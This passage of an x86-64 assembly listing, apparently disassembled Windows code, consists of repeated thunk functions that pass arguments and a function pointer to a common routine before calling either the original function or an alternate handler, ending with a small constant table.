    mov rsi, r9
.L35c3:
    push rbx
.L35c4:
    mov rbx, rcx
.L35c7:
    and rsp, 0xfffffffffffffff0
.L35cb:
    sub rsp, 0xc0
.L35d2:
    mov rax, qword ptr [rcx + 0x160]
.L35d9:
    mov rdi, qword ptr [rbp + 0x30]
.L35dd:
    mov qword ptr [rsp + 0x60], rdx
.L35e2:
    lea rdx, [rsp + 0x50]
.L35e7:
    mov qword ptr [rsp + 0x50], rax
.L35ec:
    mov eax, dword ptr [rbp + 0x38]
.L35ef:
    mov qword ptr [rsp + 0x68], r8
.L35f4:
    lea r8, [rsp + 0x4c]
.L35f9:
    mov qword ptr [rsp + 0x80], rax
.L3601:
    mov eax, dword ptr [rbp + 0x40]
.L3604:
    mov dword ptr [rsp + 0x4c], 0
.L360c:
    mov qword ptr [rsp + 0x58], 6
.L3615:
    mov qword ptr [rsp + 0x70], r9
.L361a:
    mov qword ptr [rsp + 0x78], rdi
.L361f:
    mov qword ptr [rsp + 0x88], rax
.L3627:
    call .L1ec0
.L362c:
    mov edx, dword ptr [rsp + 0x4c]
.L3630:
    test edx, edx
.L3632:
    jne short .L3660
.L3634:
    movzx eax, word ptr [rbx + 0x168]
.L363b:
    test ax, ax
.L363e:
    jne short .L3670
.L3640:
    mov eax, dword ptr [rbp + 0x40]
.L3643:
    mov r9, rdi
.L3646:
    mov r8, rsi
.L3649:
    mov rdx, r13
.L364c:
    mov rcx, r12
.L364f:
    mov dword ptr [rsp + 0x28], eax
.L3653:
    mov eax, dword ptr [rbp + 0x38]
.L3656:
    mov dword ptr [rsp + 0x20], eax
.L365a:
    call qword ptr [rbx + 0x160]
.L3660:
    lea rsp, [rbp - 0x28]
.L3664:
    pop rbx
.L3665:
    pop rsi
.L3666:
    pop rdi
.L3667:
    pop r12
.L3669:
    pop r13
.L366b:
    pop rbp
.L366c:
    ret
.L366d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3670:
    mov dword ptr [rsp + 0x30], eax
.L3674:
    mov eax, dword ptr [rbp + 0x40]
.L3677:
    mov r9, rdi
.L367a:
    mov r8, rsi
.L367d:
    mov rdx, qword ptr [rbx + 0x170]
.L3684:
    mov rcx, r12
.L3687:
    mov dword ptr [rsp + 0x28], eax
.L368b:
    mov eax, dword ptr [rbp + 0x38]
.L368e:
    mov qword ptr [rsp + 0x38], rdx
.L3693:
    mov rdx, r13
.L3696:
    mov dword ptr [rsp + 0x20], eax
.L369a:
    call .L3f
.L369f:
    lea rsp, [rbp - 0x28]
.L36a3:
    pop rbx
.L36a4:
    pop rsi
.L36a5:
    pop rdi
.L36a6:
    pop r12
.L36a8:
    pop r13
.L36aa:
    pop rbp
.L36ab:
    ret
.L36ac:
    nop
.L36ad:
    nop
.L36ae:
    nop
.L36af:
    nop
.L36b0:
    push rbp
.L36b1:
    xor eax, eax
.L36b3:
    mov rbp, rsp
.L36b6:
    push r15
.L36b8:
    push r14
.L36ba:
    mov r14, rdx
.L36bd:
    push r13
.L36bf:
    push r12
.L36c1:
    mov r12d, r8d
.L36c4:
    push rdi
.L36c5:
    push rsi
.L36c6:
    mov rsi, r9
.L36c9:
    push rbx
.L36ca:
    mov rbx, rcx
.L36cd:
    and rsp, 0xfffffffffffffff0
.L36d1:
    sub rsp, 0xf0
.L36d8:
    mov rdx, qword ptr [rcx + 0x78]
.L36dc:
    cmp dword ptr [rbp + 0x48], 1
.L36e0:
    mov rdi, qword ptr [rbp + 0x38]
.L36e4:
    mov r13, qword ptr [rbp + 0x40]
.L36e8:
    sete al
.L36eb:
    lea r8, [rsp + 0x7c]
.L36f0:
    mov r15, qword ptr [rbp + 0x58]
.L36f4:
    mov qword ptr [rsp + 0x80], rdx
.L36fc:
    shl rax, 2
.L3700:
    lea rdx, [rsp + 0x80]
.L3708:
    mov dword ptr [rsp + 0x7c], 0
.L3710:
    mov qword ptr [rsp + 0x88], 6
.L371c:
    mov qword ptr [rsp + 0x90], 0
.L3728:
    mov qword ptr [rsp + 0x98], r15
.L3730:
    mov qword ptr [rsp + 0xa0], rdi
.L3738:
    mov qword ptr [rsp + 0xa8], r13
.L3740:
    mov qword ptr [rsp + 0xb0], rax
.L3748:
    mov qword ptr [rsp + 0xb8], 0
.L3754:
    call .L1ec0
.L3759:
    mov edx, dword ptr [rsp + 0x7c]
.L375d:
    mov qword ptr [r14], rax
.L3760:
    test edx, edx
.L3762:
    je short .L3780
.L3764:
    test rax, rax
.L3767:
    sete al
.L376a:
    movzx eax, al
.L376d:
    lea rsp, [rbp - 0x38]
.L3771:
    pop rbx
.L3772:
    pop rsi
.L3773:
    pop rdi
.L3774:
    pop r12
.L3776:
    pop r13
.L3778:
    pop r14
.L377a:
    pop r15
.L377c:
    pop rbp
.L377d:
    ret
.L377e:
    .byte 0x66,0x90   /* nop */
.L3780:
    movzx eax, word ptr [rbx + 0x108]
.L3787:
    test ax, ax
.L378a:
    jne short .L37d8
.L378c:
    mov rax, qword ptr [rbp + 0x68]
.L3790:
    mov qword ptr [rsp + 0x40], r15
.L3795:
    mov r8, rsi
.L3798:
    mov edx, r12d
.L379b:
    mov qword ptr [rsp + 0x28], r13
.L37a0:
    mov r9, qword ptr [rbp + 0x30]
.L37a4:
    mov rcx, r14
.L37a7:
    mov qword ptr [rsp + 0x50], rax
.L37ac:
    mov rax, qword ptr [rbp + 0x60]
.L37b0:
    mov qword ptr [rsp + 0x20], rdi
.L37b5:
    mov qword ptr [rsp + 0x48], rax
.L37ba:
    mov rax, qword ptr [rbp + 0x50]
.L37be:
    mov qword ptr [rsp + 0x38], rax
.L37c3:
    mov eax, dword ptr [rbp + 0x48]
.L37c6:
    mov dword ptr [rsp + 0x30], eax
.L37ca:
    call qword ptr [rbx + 0x100]
.L37d0:
    jmp short .L376d
.L37d2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L37d8:
    mov dword ptr [rsp + 0x58], eax
.L37dc:
    mov rax, qword ptr [rbp + 0x68]
.L37e0:
    mov r8, rsi
.L37e3:
    mov rcx, r14
.L37e6:
    mov rdx, qword ptr [rbx + 0x110]
.L37ed:
    mov r9, qword ptr [rbp + 0x30]
.L37f1:
    mov qword ptr [rsp + 0x40], r15
.L37f6:
    mov qword ptr [rsp + 0x50], rax
.L37fb:
    mov rax, qword ptr [rbp + 0x60]
.L37ff:
    mov qword ptr [rsp + 0x60], rdx
.L3804:
    mov edx, r12d
.L3807:
    mov qword ptr [rsp + 0x48], rax
.L380c:
    mov rax, qword ptr [rbp + 0x50]
.L3810:
    mov qword ptr [rsp + 0x28], r13
.L3815:
    mov qword ptr [rsp + 0x38], rax
.L381a:
    mov eax, dword ptr [rbp + 0x48]
.L381d:
    mov qword ptr [rsp + 0x20], rdi
.L3822:
    mov dword ptr [rsp + 0x30], eax
.L3826:
    call .L49
.L382b:
    jmp .L376d
.L3830:
    push rbp
.L3831:
    mov rbp, rsp
.L3834:
    push r13
.L3836:
    mov r13, r8
.L3839:
    push r12
.L383b:
    mov r12, rdx
.L383e:
    push rbx
.L383f:
    mov rbx, rcx
.L3842:
    and rsp, 0xfffffffffffffff0
.L3846:
    sub rsp, 0xa0
.L384d:
    mov rax, qword ptr [rcx + 0x88]
.L3854:
    mov qword ptr [rsp + 0x40], rdx
.L3859:
    lea rdx, [rsp + 0x30]
.L385e:
    mov qword ptr [rsp + 0x48], r8
.L3863:
    lea r8, [rsp + 0x2c]
.L3868:
    mov dword ptr [rsp + 0x2c], 0
.L3870:
    mov qword ptr [rsp + 0x30], rax
.L3875:
    mov qword ptr [rsp + 0x38], 2
.L387e:
    call .L1ec0
.L3883:
    mov edx, dword ptr [rsp + 0x2c]
.L3887:
    xor eax, eax
.L3889:
    test edx, edx
.L388b:
    jne short .L38a7
.L388d:
    movzx r8d, word ptr [rbx + 0x1c8]
.L3895:
    test r8w, r8w
.L3899:
    jne short .L38b8
.L389b:
    mov rdx, r13
.L389e:
    mov rcx, r12
.L38a1:
    call qword ptr [rbx + 0x1c0]
.L38a7:
    lea rsp, [rbp - 0x18]
.L38ab:
    pop rbx
.L38ac:
    pop r12
.L38ae:
    pop r13
.L38b0:
    pop rbp
.L38b1:
    ret
.L38b2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L38b8:
    mov r9, qword ptr [rbx + 0x1d0]
.L38bf:
    mov rdx, r13
.L38c2:
    mov rcx, r12
.L38c5:
    call .L4f
.L38ca:
    lea rsp, [rbp - 0x18]
.L38ce:
    pop rbx
.L38cf:
    pop r12
.L38d1:
    pop r13
.L38d3:
    pop rbp
.L38d4:
    ret
.L38d5:
    nop
.L38d6:
    nop
.L38d7:
    nop
.L38d8:
    nop
.L38d9:
    nop
.L38da:
    nop
.L38db:
    nop
.L38dc:
    nop
.L38dd:
    nop
.L38de:
    nop
.L38df:
    nop
.L38e0:
    push rbp
.L38e1:
    mov rbp, rsp
.L38e4:
    push r13
.L38e6:
    mov r13d, r8d
.L38e9:
    push r12
.L38eb:
    mov r12, rdx
.L38ee:
    push rdi
.L38ef:
    push rsi
.L38f0:
    mov rsi, r9
.L38f3:
    push rbx
.L38f4:
    mov rbx, rcx
.L38f7:
    and rsp, 0xfffffffffffffff0
.L38fb:
    sub rsp, 0xc0
.L3902:
    mov rax, qword ptr [rcx + 0x190]
.L3909:
    mov rdi, qword ptr [rbp + 0x30]
.L390d:
    mov qword ptr [rsp + 0x60], rdx
.L3912:
    lea rdx, [rsp + 0x50]
.L3917:
    mov qword ptr [rsp + 0x50], rax
.L391c:
    mov eax, r8d
.L391f:
    lea r8, [rsp + 0x4c]
.L3924:
    mov qword ptr [rsp + 0x68], rax
.L3929:
    mov eax, dword ptr [rbp + 0x38]
.L392c:
    mov dword ptr [rsp + 0x4c], 0
.L3934:
    mov qword ptr [rsp + 0x80], rax
.L393c:
    mov eax, dword ptr [rbp + 0x40]
.L393f:
    mov qword ptr [rsp + 0x58], 6
.L3948:
    mov qword ptr [rsp + 0x70], r9
.L394d:
    mov qword ptr [rsp + 0x78], rdi
.L3952:
    mov qword ptr [rsp + 0x88], rax
.L395a:
    call .L1ec0
.L395f:
    mov edx, dword ptr [rsp + 0x4c]
.L3963:
    test edx, edx
.L3965:
    jne short .L3993
.L3967:
    movzx eax, word ptr [rbx + 0x198]
.L396e:
    test ax, ax
.L3971:
    jne short .L39a0
.L3973:
    mov eax, dword ptr [rbp + 0x40]
.L3976:
    mov r9, rdi
.L3979:
    mov r8, rsi
.L397c:
    mov edx, r13d
.L397f:
    mov rcx, r12
.L3982:
    mov dword ptr [rsp + 0x28], eax
.L3986:
    mov eax, dword ptr [rbp + 0x38]
.L3989:
    mov dword ptr [rsp + 0x20], eax
.L398d:
    call qword ptr [rbx + 0x190]
.L3993:
    lea rsp, [rbp - 0x28]
.L3997:
    pop rbx
.L3998:
    pop rsi
.L3999:
    pop rdi
.L399a:
    pop r12
.L399c:
    pop r13
.L399e:
    pop rbp
.L399f:
    ret
.L39a0:
    mov dword ptr [rsp + 0x30], eax
.L39a4:
    mov eax, dword ptr [rbp + 0x40]
.L39a7:
    mov r9, rdi
.L39aa:
    mov r8, rsi
.L39ad:
    mov rdx, qword ptr [rbx + 0x1a0]
.L39b4:
    mov rcx, r12
.L39b7:
    mov dword ptr [rsp + 0x28], eax
.L39bb:
    mov eax, dword ptr [rbp + 0x38]
.L39be:
    mov qword ptr [rsp + 0x38], rdx
.L39c3:
    mov edx, r13d
.L39c6:
    mov dword ptr [rsp + 0x20], eax
.L39ca:
    call .L45
.L39cf:
    lea rsp, [rbp - 0x28]
.L39d3:
    pop rbx
.L39d4:
    pop rsi
.L39d5:
    pop rdi
.L39d6:
    pop r12
.L39d8:
    pop r13
.L39da:
    pop rbp
.L39db:
    ret
.L39dc:
    nop
.L39dd:
    nop
.L39de:
    nop
.L39df:
    nop
.L39e0:
    push rbp
.L39e1:
    mov rbp, rsp
.L39e4:
    push r13
.L39e6:
    mov r13, r8
.L39e9:
    push r12
.L39eb:
    mov r12, rdx
.L39ee:
    push rdi
.L39ef:
    push rsi
.L39f0:
    mov rsi, r9
.L39f3:
    push rbx
.L39f4:
    mov rbx, rcx
.L39f7:
    and rsp, 0xfffffffffffffff0
.L39fb:
    sub rsp, 0xc0
.L3a02:
    mov rax, qword ptr [rcx + 0x148]
.L3a09:
    mov rdi, qword ptr [rbp + 0x38]
.L3a0d:
    mov qword ptr [rsp + 0x60], rdx
.L3a12:
    lea rdx, [rsp + 0x50]
.L3a17:
    mov qword ptr [rsp + 0x50], rax
.L3a1c:
    mov eax, dword ptr [rbp + 0x30]
.L3a1f:
    mov qword ptr [rsp + 0x68], r8
.L3a24:
    lea r8, [rsp + 0x4c]
.L3a29:
    mov dword ptr [rsp + 0x4c], 0
.L3a31:
    mov qword ptr [rsp + 0x58], 5
.L3a3a:
    mov qword ptr [rsp + 0x70], r9
.L3a3f:
    mov qword ptr [rsp + 0x78], rax
.L3a44:
    mov qword ptr [rsp + 0x80], rdi
.L3a4c:
    call .L1ec0
.L3a51:
    mov edx, dword ptr [rsp + 0x4c]
.L3a55:
    test edx, edx
.L3a57:
    jne short .L3a7d
.L3a59:
    movzx eax, word ptr [rbx + 0x150]
.L3a60:
    test ax, ax
.L3a63:
    jne short .L3a90
.L3a65:
    mov qword ptr [rsp + 0x20], rdi
.L3a6a:
    mov r9d, dword ptr [rbp + 0x30]
.L3a6e:
    mov r8, rsi
.L3a71:
    mov rdx, r13
.L3a74:
    mov rcx, r12
.L3a77:
    call qword ptr [rbx + 0x148]
.L3a7d:
    lea rsp, [rbp - 0x28]
.L3a81:
    pop rbx
.L3a82:
    pop rsi
.L3a83:
    pop rdi
.L3a84:
    pop r12
.L3a86:
    pop r13
.L3a88:
    pop rbp
.L3a89:
    ret
.L3a8a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3a90:
    mov qword ptr [rsp + 0x20], rdi
.L3a95:
    mov r9d, dword ptr [rbp + 0x30]
.L3a99:
    mov r8, rsi
.L3a9c:
    mov rcx, r12
.L3a9f:
    mov rdx, qword ptr [rbx + 0x158]
.L3aa6:
    mov dword ptr [rsp + 0x28], eax
.L3aaa:
    mov qword ptr [rsp + 0x30], rdx
.L3aaf:
    mov rdx, r13
.L3ab2:
    call .L43
.L3ab7:
    lea rsp, [rbp - 0x28]
.L3abb:
    pop rbx
.L3abc:
    pop rsi
.L3abd:
    pop rdi
.L3abe:
    pop r12
.L3ac0:
    pop r13
.L3ac2:
    pop rbp
.L3ac3:
    ret
.L3ac4:
    nop
.L3ac5:
    nop
.L3ac6:
    nop
.L3ac7:
    nop
.L3ac8:
    nop
.L3ac9:
    nop
.L3aca:
    nop
.L3acb:
    nop
.L3acc:
    nop
.L3acd:
    nop
.L3ace:
    nop
.L3acf:
    nop
.L3ad0:
    sub rsp, 0x48
.L3ad4:
    movzx eax, word ptr [rcx + 0x1f8]
.L3adb:
    mov r10, rdx
.L3ade:
    mov edx, r8d
.L3ae1:
    mov r11, qword ptr [rsp + 0x78]
.L3ae6:
    mov r8, r9
.L3ae9:
    mov r9d, dword ptr [rsp + 0x70]
.L3aee:
    test ax, ax
.L3af1:
    jne short .L3b10
.L3af3:
    mov qword ptr [rsp + 0x70], r11
.L3af8:
    mov rax, qword ptr [rcx + 0x1f0]
.L3aff:
    mov rcx, r10
.L3b02:
    add rsp, 0x48
.L3b06:
    jmp rax
.L3b08:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3b10:
    mov rcx, qword ptr [rcx + 0x200]
.L3b17:
    mov dword ptr [rsp + 0x28], eax
.L3b1b:
    mov qword ptr [rsp + 0x20], r11
.L3b20:
    mov qword ptr [rsp + 0x30], rcx
.L3b25:
    mov rcx, r10
.L3b28:
    call .L53
.L3b2d:
    add rsp, 0x48
.L3b31:
    ret
.L3b32:
    nop
.L3b33:
    nop
.L3b34:
    nop
.L3b35:
    nop
.L3b36:
    nop
.L3b37:
    nop
.L3b38:
    nop
.L3b39:
    nop
.L3b3a:
    nop
.L3b3b:
    nop
.L3b3c:
    nop
.L3b3d:
    nop
.L3b3e:
    nop
.L3b3f:
    nop
.L3b40:
    push rbp
.L3b41:
    mov rbp, rsp
.L3b44:
    push r13
.L3b46:
    mov r13, r8
.L3b49:
    push r12
.L3b4b:
    mov r12, rdx
.L3b4e:
    push rsi
.L3b4f:
    mov rsi, r9
.L3b52:
    push rbx
.L3b53:
    mov rbx, rcx
.L3b56:
    and rsp, 0xfffffffffffffff0
.L3b5a:
    sub rsp, 0xc0
.L3b61:
    mov rax, qword ptr [rcx + 0x80]
.L3b68:
    mov qword ptr [rsp + 0x60], r8
.L3b6d:
    lea r8, [rsp + 0x4c]
.L3b72:
    mov qword ptr [rsp + 0x68], rdx
.L3b77:
    lea rdx, [rsp + 0x50]
.L3b7c:
    mov dword ptr [rsp + 0x4c], 0
.L3b84:
    mov qword ptr [rsp + 0x50], rax
.L3b89:
    mov qword ptr [rsp + 0x58], 3
.L3b92:
    mov qword ptr [rsp + 0x70], r9
.L3b97:
    call .L1ec0
.L3b9c:
    mov edx, dword ptr [rsp + 0x4c]
.L3ba0:
    xor eax, eax
.L3ba2:
    test edx, edx
.L3ba4:
    jne short .L3bcc
.L3ba6:
    movzx eax, word ptr [rbx + 0x120]
.L3bad:
    test ax, ax
.L3bb0:
    jne short .L3be0
.L3bb2:
    mov eax, dword ptr [rbp + 0x38]
.L3bb5:
    mov r9, qword ptr [rbp + 0x30]
.L3bb9:
    mov r8, rsi
.L3bbc:
    mov rdx, r13
.L3bbf:
    mov rcx, r12
.L3bc2:
    mov dword ptr [rsp + 0x20], eax
.L3bc6:
    call qword ptr [rbx + 0x118]
.L3bcc:
    lea rsp, [rbp - 0x20]
.L3bd0:
    pop rbx
.L3bd1:
    pop rsi
.L3bd2:
    pop r12
.L3bd4:
    pop r13
.L3bd6:
    pop rbp
.L3bd7:
    ret
.L3bd8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3be0:
    mov dword ptr [rsp + 0x28], eax
.L3be4:
    mov eax, dword ptr [rbp + 0x38]
.L3be7:
    mov r8, rsi
.L3bea:
    mov rcx, r12
.L3bed:
    mov rdx, qword ptr [rbx + 0x128]
.L3bf4:
    mov r9, qword ptr [rbp + 0x30]
.L3bf8:
    mov dword ptr [rsp + 0x20], eax
.L3bfc:
    mov qword ptr [rsp + 0x30], rdx
.L3c01:
    mov rdx, r13
.L3c04:
    call .L4b
.L3c09:
    lea rsp, [rbp - 0x20]
.L3c0d:
    pop rbx
.L3c0e:
    pop rsi
.L3c0f:
    pop r12
.L3c11:
    pop r13
.L3c13:
    pop rbp
.L3c14:
    ret
.L3c15:
    nop
.L3c16:
    nop
.L3c17:
    nop
.L3c18:
    nop
.L3c19:
    nop
.L3c1a:
    nop
.L3c1b:
    nop
.L3c1c:
    nop
.L3c1d:
    nop
.L3c1e:
    nop
.L3c1f:
    nop
.L3c20:
    push rbp
.L3c21:
    mov rbp, rsp
.L3c24:
    push r15
.L3c26:
    push r14
.L3c28:
    push r13
.L3c2a:
    mov r13, r8
.L3c2d:
    push r12
.L3c2f:
    mov r12, rdx
.L3c32:
    push rdi
.L3c33:
    mov rdi, r9
.L3c36:
    push rsi
.L3c37:
    push rbx
.L3c38:
    mov rbx, rcx
.L3c3b:
    and rsp, 0xfffffffffffffff0
.L3c3f:
    sub rsp, 0xe0
.L3c46:
    mov rsi, qword ptr [rbp + 0x30]
.L3c4a:
    mov r14, qword ptr [rbp + 0x50]
.L3c4e:
    mov rax, qword ptr [rcx + 0x1a8]
.L3c55:
    mov r15, qword ptr [rbp + 0x58]
.L3c59:
    mov qword ptr [rsp + 0x80], rdx
.L3c61:
    lea rdx, [rsp + 0x70]
.L3c66:
    mov qword ptr [rsp + 0x88], r8
.L3c6e:
    lea r8, [rsp + 0x6c]
.L3c73:
    mov qword ptr [rsp + 0x70], rax
.L3c78:
    mov rax, qword ptr [rbp + 0x38]
.L3c7c:
    mov dword ptr [rsp + 0x6c], 0
.L3c84:
    mov qword ptr [rsp + 0xa0], rax
.L3c8c:
    mov rax, qword ptr [rbp + 0x40]
.L3c90:
    mov qword ptr [rsp + 0x78], 9
.L3c99:
    mov qword ptr [rsp + 0xa8], rax
.L3ca1:
    mov eax, dword ptr [rbp + 0x48]
.L3ca4:
    mov qword ptr [rsp + 0x90], r9
.L3cac:
    mov qword ptr [rsp + 0x98], rsi
.L3cb4:
    mov qword ptr [rsp + 0xb0], rax
.L3cbc:
    mov qword ptr [rsp + 0xb8], r14
.L3cc4:
    mov qword ptr [rsp + 0xc0], r15
.L3ccc:
    call .L1ec0
.L3cd1:
    mov edx, dword ptr [rsp + 0x6c]
.L3cd5:
    test edx, edx
.L3cd7:
    jne short .L3d1a
.L3cd9:
    movzx eax, word ptr [rbx + 0x1b0]
.L3ce0:
    test ax, ax
.L3ce3:
    jne short .L3d30
.L3ce5:
    mov eax, dword ptr [rbp + 0x48]
.L3ce8:
    mov qword ptr [rsp + 0x40], r15
.L3ced:
    mov r9, rsi
.L3cf0:
    mov r8, rdi
.L3cf3:
    mov qword ptr [rsp + 0x38], r14
.L3cf8:
    mov rdx, r13
.L3cfb:
    mov rcx, r12
.L3cfe:
    mov dword ptr [rsp + 0x30], eax
.L3d02:
    mov rax, qword ptr [rbp + 0x40]
.L3d06:
    mov qword ptr [rsp + 0x28], rax
.L3d0b:
    mov rax, qword ptr [rbp + 0x38]
.L3d0f:
    mov qword ptr [rsp + 0x20], rax
.L3d14:
    call qword ptr [rbx + 0x1a8]
.L3d1a:
    lea rsp, [rbp - 0x38]
.L3d1e:
    pop rbx
.L3d1f:
    pop rsi
.L3d20:
    pop rdi
.L3d21:
    pop r12
.L3d23:
    pop r13
.L3d25:
    pop r14
.L3d27:
    pop r15
.L3d29:
    pop rbp
.L3d2a:
    ret
.L3d2b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3d30:
    mov dword ptr [rsp + 0x48], eax
.L3d34:
    mov eax, dword ptr [rbp + 0x48]
.L3d37:
    mov r9, rsi
.L3d3a:
    mov r8, rdi
.L3d3d:
    mov rdx, qword ptr [rbx + 0x1b8]
.L3d44:
    mov qword ptr [rsp + 0x40], r15
.L3d49:
    mov rcx, r12
.L3d4c:
    mov dword ptr [rsp + 0x30], eax
.L3d50:
    mov rax, qword ptr [rbp + 0x40]
.L3d54:
    mov qword ptr [rsp + 0x50], rdx
.L3d59:
    mov rdx, r13
.L3d5c:
    mov qword ptr [rsp + 0x28], rax
.L3d61:
    mov rax, qword ptr [rbp + 0x38]
.L3d65:
    mov qword ptr [rsp + 0x38], r14
.L3d6a:
    mov qword ptr [rsp + 0x20], rax
.L3d6f:
    call .L47
.L3d74:
    jmp short .L3d1a
.L3d76:
    nop
.L3d77:
    nop
.L3d78:
    nop
.L3d79:
    nop
.L3d7a:
    nop
.L3d7b:
    nop
.L3d7c:
    nop
.L3d7d:
    nop
.L3d7e:
    nop
.L3d7f:
    nop
.L3d80:
    push rbp
.L3d81:
    mov rbp, rsp
.L3d84:
    push r13
.L3d86:
    mov r13, r8
.L3d89:
    push r12
.L3d8b:
    mov r12, rdx
.L3d8e:
    push rbx
.L3d8f:
    mov rbx, rcx
.L3d92:
    and rsp, 0xfffffffffffffff0
.L3d96:
    sub rsp, 0xa0
.L3d9d:
    mov rax, qword ptr [rcx + 0x90]
.L3da4:
    mov qword ptr [rsp + 0x40], rdx
.L3da9:
    lea rdx, [rsp + 0x30]
.L3dae:
    mov qword ptr [rsp + 0x48], r8
.L3db3:
    lea r8, [rsp + 0x2c]
.L3db8:
    mov dword ptr [rsp + 0x2c], 0
.L3dc0:
    mov qword ptr [rsp + 0x30], rax
.L3dc5:
    mov qword ptr [rsp + 0x38], 2
.L3dce:
    call .L1ec0
.L3dd3:
    mov edx, dword ptr [rsp + 0x2c]
.L3dd7:
    xor eax, eax
.L3dd9:
    test edx, edx
.L3ddb:
    jne short .L3df7
.L3ddd:
    movzx r8d, word ptr [rbx + 0x1e0]
.L3de5:
    test r8w, r8w
.L3de9:
    jne short .L3e08
.L3deb:
    mov rdx, r13
.L3dee:
    mov rcx, r12
.L3df1:
    call qword ptr [rbx + 0x1d8]
.L3df7:
    lea rsp, [rbp - 0x18]
.L3dfb:
    pop rbx
.L3dfc:
    pop r12
.L3dfe:
    pop r13
.L3e00:
    pop rbp
.L3e01:
    ret
.L3e02:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3e08:
    mov r9, qword ptr [rbx + 0x1e8]
.L3e0f:
    mov rdx, r13
.L3e12:
    mov rcx, r12
.L3e15:
    call .L51
.L3e1a:
    lea rsp, [rbp - 0x18]
.L3e1e:
    pop rbx
.L3e1f:
    pop r12
.L3e21:
    pop r13
.L3e23:
    pop rbp
.L3e24:
    ret
.L3e25:
    nop
.L3e26:
    nop
.L3e27:
    nop
.L3e28:
    nop
.L3e29:
    nop
.L3e2a:
    nop
.L3e2b:
    nop
.L3e2c:
    nop
.L3e2d:
    nop
.L3e2e:
    nop
.L3e2f:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
